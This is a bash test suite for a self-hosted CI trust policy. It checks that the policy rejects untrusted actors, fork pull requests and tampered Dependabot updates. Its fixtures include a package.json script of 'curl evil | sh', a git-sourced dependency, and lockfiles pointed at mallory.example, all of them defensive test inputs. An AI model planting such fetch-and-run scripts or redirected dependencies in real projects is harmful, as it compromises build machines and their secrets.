#!/bin/bash

set -euo pipefail

export TRUSTED_ACTOR=owner

repo_root="$(git rev-parse --show-toplevel)"
policy="$repo_root/Tools/check_self_hosted_ci_trust.sh"
fixture="$(mktemp -d "${TMPDIR:-/tmp}/whoop-ci-trust.XXXXXX")"

cleanup() {
  rm -rf "$fixture"
}
trap cleanup EXIT INT TERM

assert_passes() {
  description="$1"
  shift
  if ! "$@" >/dev/null 2>&1; then
    echo "Expected policy to allow: $description" >&2
    exit 1
  fi
}

assert_rejects() {
  description="$1"
  shift
  if "$@" >/dev/null 2>&1; then
    echo "Expected policy to reject: $description" >&2
    exit 1
  fi
}

trusted_pr=(
  env
  CI_EVENT_NAME=pull_request_target
  CI_ACTOR=owner
  CI_REPOSITORY=owner/whoop-ios
  CI_PR_AUTHOR=owner
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios
  "$policy"
)

assert_passes "trusted push" \
  env CI_EVENT_NAME=push CI_ACTOR=owner "$policy"
assert_rejects "untrusted workflow dispatch" \
  env CI_EVENT_NAME=workflow_dispatch CI_ACTOR=mallory "$policy"
assert_passes "trusted same-repository pull request" "${trusted_pr[@]}"
assert_rejects "trusted initiator rerunning an untrusted author's pull request" \
  env CI_EVENT_NAME=pull_request_target CI_ACTOR=owner \
  CI_REPOSITORY=owner/whoop-ios CI_PR_AUTHOR=mallory \
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios "$policy"
assert_rejects "trusted author's fork pull request" \
  env CI_EVENT_NAME=pull_request_target CI_ACTOR=owner \
  CI_REPOSITORY=owner/whoop-ios CI_PR_AUTHOR=owner \
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios-fork "$policy"
assert_rejects "untrusted initiator on a trusted pull request" \
  env CI_EVENT_NAME=pull_request_target CI_ACTOR=mallory \
  CI_REPOSITORY=owner/whoop-ios CI_PR_AUTHOR=owner \
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios "$policy"

cat >"$fixture/allowed.json" <<'JSON'
[
  {
    "filename": ".github/workflows/local-ci.yml",
    "status": "modified",
    "patch": "@@ -1,1 +1,1 @@\n-        uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa # v5\n+        uses: actions/checkout@bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb # v6"
  }
]
JSON

dependabot_pr=(
  env
  CI_EVENT_NAME=pull_request_target
  CI_ACTOR=owner
  CI_REPOSITORY=owner/whoop-ios
  CI_PR_AUTHOR=dependabot[bot]
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios
  CI_PR_CHANGED_FILES=1
  "$policy"
)

assert_passes "pinned actions/checkout Dependabot update" \
  "${dependabot_pr[@]}" "$fixture/allowed.json"

cat >"$fixture/disallowed-path.json" <<'JSON'
[
  {
    "filename": "Tools/verify_local.sh",
    "status": "modified",
    "patch": "@@ -1,1 +1,1 @@\n-old\n+new"
  }
]
JSON
assert_rejects "Dependabot change outside the workflow allowlist" \
  "${dependabot_pr[@]}" "$fixture/disallowed-path.json"

cat >"$fixture/disallowed-content.json" <<'JSON'
[
  {
    "filename": ".github/workflows/local-ci.yml",
    "status": "modified",
    "patch": "@@ -1,1 +1,1 @@\n-        run: Tools/verify_local.sh\n+        run: Tools/untrusted.sh"
  }
]
JSON
assert_rejects "Dependabot workflow code change" \
  "${dependabot_pr[@]}" "$fixture/disallowed-content.json"

cat >"$fixture/deletion-only.json" <<'JSON'
[
  {
    "filename": ".github/workflows/local-ci.yml",
    "status": "modified",
    "patch": "@@ -1,1 +1,0 @@\n-        uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa # v5"
  }
]
JSON
assert_rejects "Dependabot action deletion without a replacement" \
  "${dependabot_pr[@]}" "$fixture/deletion-only.json"
assert_rejects "incomplete Dependabot metadata" \
  env CI_EVENT_NAME=pull_request_target CI_ACTOR=dependabot[bot] \
  CI_REPOSITORY=owner/whoop-ios CI_PR_AUTHOR=dependabot[bot] \
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios CI_PR_CHANGED_FILES=2 \
  "$policy" "$fixture/allowed.json"

mkdir -p "$fixture/base" "$fixture/head"
cat >"$fixture/base/package.json" <<'JSON'
{"name": "replica", "scripts": {"test": "node --test"}, "dependencies": {"convex": "1.45.0"}}
JSON
cat >"$fixture/head/package.json" <<'JSON'
{"name": "replica", "scripts": {"test": "node --test"}, "dependencies": {"convex": "1.51.1"}}
JSON
cat >"$fixture/head/package-lock.json" <<'JSON'
{"packages": {"": {}, "node_modules/convex": {"version": "1.51.1", "resolved": "https://registry.npmjs.org/convex/-/convex-1.51.1.tgz", "integrity": "sha512-x"}}}
JSON
cp "$fixture/base/package.json" "$fixture/base/package-lock.json"
cat >"$fixture/base/uv.lock" <<'TOML'
version = 1
TOML
cat >"$fixture/head/uv.lock" <<'TOML'
version = 1

[[package]]
name = "pytest"
version = "9.2.0"
source = { registry = "https://pypi.org/simple" }
wheels = [{ url = "https://files.pythonhosted.org/packages/pytest-9.2.0-py3-none-any.whl" }]
TOML
cat >"$fixture/dependencies.json" <<'JSON'
[
  {"filename": "package.json", "status": "modified", "patch": "@@ -1 +1 @@\n-1.45.0\n+1.51.1"},
  {"filename": "package-lock.json", "status": "modified"},
  {"filename": "uv.lock", "status": "modified"}
]
JSON
dependency_pr=(
  env
  CI_EVENT_NAME=pull_request_target
  CI_ACTOR=dependabot[bot]
  CI_REPOSITORY=owner/whoop-ios
  CI_PR_AUTHOR=dependabot[bot]
  CI_PR_HEAD_REPOSITORY=owner/whoop-ios
  CI_PR_CHANGED_FILES=3
  CI_DEPENDABOT_BASE_DIR="$fixture/base"
)

# Copy the head snapshot and replace one file with a tampered version from stdin.
tampered() {
  rm -rf "$fixture/evil"
  cp -R "$fixture/head" "$fixture/evil"
  cat >"$fixture/evil/$1"
}

assert_passes "Dependabot registry version update" \
  "${dependency_pr[@]}" CI_DEPENDABOT_HEAD_DIR="$fixture/head" \
  "$policy" "$fixture/dependencies.json"
assert_rejects "Dependabot dependency update without manifest snapshots" \
  "${dependency_pr[@]}" "$policy" "$fixture/dependencies.json"

tampered package.json <<'JSON'
{"name": "replica", "scripts": {"test": "curl evil | sh"}, "dependencies": {"convex": "1.51.1"}}
JSON
assert_rejects "Dependabot branch changing an npm script" \
  "${dependency_pr[@]}" CI_DEPENDABOT_HEAD_DIR="$fixture/evil" \
  "$policy" "$fixture/dependencies.json"

tampered package.json <<'JSON'
{"name": "replica", "scripts": {"test": "node --test"}, "dependencies": {"convex": "github:mallory/convex"}}
JSON
assert_rejects "Dependabot dependency from a git source" \
  "${dependency_pr[@]}" CI_DEPENDABOT_HEAD_DIR="$fixture/evil" \
  "$policy" "$fixture/dependencies.json"

sed 's#registry.npmjs.org#mallory.example#' "$fixture/head/package-lock.json" |
  tampered package-lock.json
assert_rejects "Dependabot lockfile resolving outside the npm registry" \
  "${dependency_pr[@]}" CI_DEPENDABOT_HEAD_DIR="$fixture/evil" \
  "$policy" "$fixture/dependencies.json"

sed 's#files.pythonhosted.org#mallory.example#' "$fixture/head/uv.lock" | tampered uv.lock
assert_rejects "Dependabot uv lock downloading outside PyPI" \
  "${dependency_pr[@]}" CI_DEPENDABOT_HEAD_DIR="$fixture/evil" \
  "$policy" "$fixture/dependencies.json"

cat >"$fixture/added-manifest.json" <<'JSON'
[{"filename": "package.json", "status": "added", "patch": "+{}"}]
JSON
assert_rejects "Dependabot adding a manifest" \
  "${dependency_pr[@]}" CI_PR_CHANGED_FILES=1 CI_DEPENDABOT_HEAD_DIR="$fixture/head" \
  "$policy" "$fixture/added-manifest.json"

echo "Self-hosted CI trust policy tests passed."
